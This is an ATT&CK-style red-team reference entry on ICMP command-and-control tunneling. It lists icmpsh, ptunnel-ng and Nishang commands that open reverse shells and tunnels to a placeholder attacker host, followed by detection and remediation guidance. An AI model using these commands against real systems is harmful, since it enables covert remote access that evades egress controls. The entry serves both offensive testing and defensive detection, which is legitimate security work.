---
id: COMM-ICMP-C2-CHANNEL
title: "ICMP C2 Channel"
category: command-and-control
attack: ["T1095", "T1572"]
platforms: ["windows", "linux", "network"]
tags: ["icmp", "tunneling", "non-application-layer", "egress"]
tools: ["icmpsh", "ptunnel-ng", "nishang", "icmpdoor"]
risk: high
---
# ICMP C2 Channel

> **ATT&CK:** T1095, T1572 · **Category:** Command & Control · **Platforms:** windows, linux, network · **OPSEC risk:** high

## Overview

ICMP C2 tunnels command-and-control data inside the data field of ICMP echo-request/echo-reply (ping) packets, a non-application-layer protocol that egress firewalls often permit while blocking arbitrary TCP/UDP. The implant stuffs tasking and output into the ICMP payload; because there is no port and no application protocol, port-based and proxy controls miss it. Bandwidth is low and it usually requires raw-socket (root/SYSTEM) privileges, so it is used as a fallback channel when web and DNS egress are blocked.

## Commands

```bash
# icmpsh: stop the attacker's Linux kernel from auto-answering pings so the master can craft its own ICMP replies; run this before the master.
sysctl -w net.ipv4.icmp_echo_ignore_all=1
# icmpsh: start the Perl master handler (<LHOST> = attacker IP, <TARGET> = victim source IP) to receive the reverse ICMP shell; run the sysctl step first. Standalone Python master forks (icmpsh-m.py) also exist.
sudo ./icmpsh-m.pl <LHOST> <TARGET>
# icmpsh: Windows victim-side client; beacons to <LHOST> with 500ms delay, 30 blank-send tolerance and 128-byte buffer.
icmpsh.exe -t <LHOST> -d 500 -b 30 -s 128
# ptunnel-ng: run with no forwarding options on the proxy host (the pivot reachable via ICMP that can reach the final target) to accept ICMP-wrapped TCP sessions.
sudo ptunnel-ng
# ptunnel-ng: on the attacker, tunnel local <LOCAL_PORT> to <TARGET>:<TARGET_PORT> over ICMP via the proxy, then point tools at 127.0.0.1:<LOCAL_PORT> (e.g. ssh).
sudo ptunnel-ng -p <PROXY> -l <LOCAL_PORT> -r <TARGET> -R <TARGET_PORT>
# Nishang: fileless PowerShell reverse ICMP shell that pairs with the icmpsh master listening on <LHOST>.
Invoke-PowerShellIcmp -IPAddress <LHOST>
```

## Detection & OPSEC

ICMP C2 is loud to anyone inspecting packet payloads. Legitimate pings carry small, fixed, predictable data (Windows ~32 bytes of 'abcdef...', Linux ~48/56 bytes of a timestamp pattern); tunnels produce large, variable, high-entropy payloads, asymmetric request/reply sizes and sustained echo volume from one host. NetFlow/IPFIX exposes anomalous ICMP byte counts and packet rates; Suricata/Snort ship rules for oversized or high-entropy ICMP data and for known tools (icmpsh, ptunnel). Zeek does not parse ICMP payloads by default, so rely on IDS, firewall flow logs and payload length/entropy analytics. On the host, EDR may capture creation of raw ICMP sockets (SOCK_RAW) and a non-ping process (powershell.exe, a custom binary) emitting ICMP, which is abnormal. Noise level: high — abnormal ICMP is one of the easier covert channels to flag wherever payload or flow inspection exists.

## Remediation

Deny or tightly rate-limit outbound ICMP echo at the egress firewall, permitting it only from designated monitoring hosts to specific destinations. Enforce default-deny egress so only required protocols leave the network, and inspect ICMP payload size/entropy with an IDS (Suricata/Snort) that alerts on oversized or non-standard echo data and known-tool signatures. Where ICMP must be allowed, normalize/strip payloads and cap echo-data length at the firewall. Correlate per-host ICMP volume in NetFlow and alert on any host generating sustained or large ICMP flows, and use EDR to flag non-ping processes opening raw sockets.

## References

- https://attack.mitre.org/techniques/T1095/
- https://github.com/inquisb/icmpsh
- https://github.com/utoni/ptunnel-ng

